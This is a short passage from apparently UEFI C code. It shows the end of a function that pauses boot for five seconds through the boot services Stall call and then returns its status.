    gST->BootServices->Stall(5 * 1000 * 1000);
    return status;
}
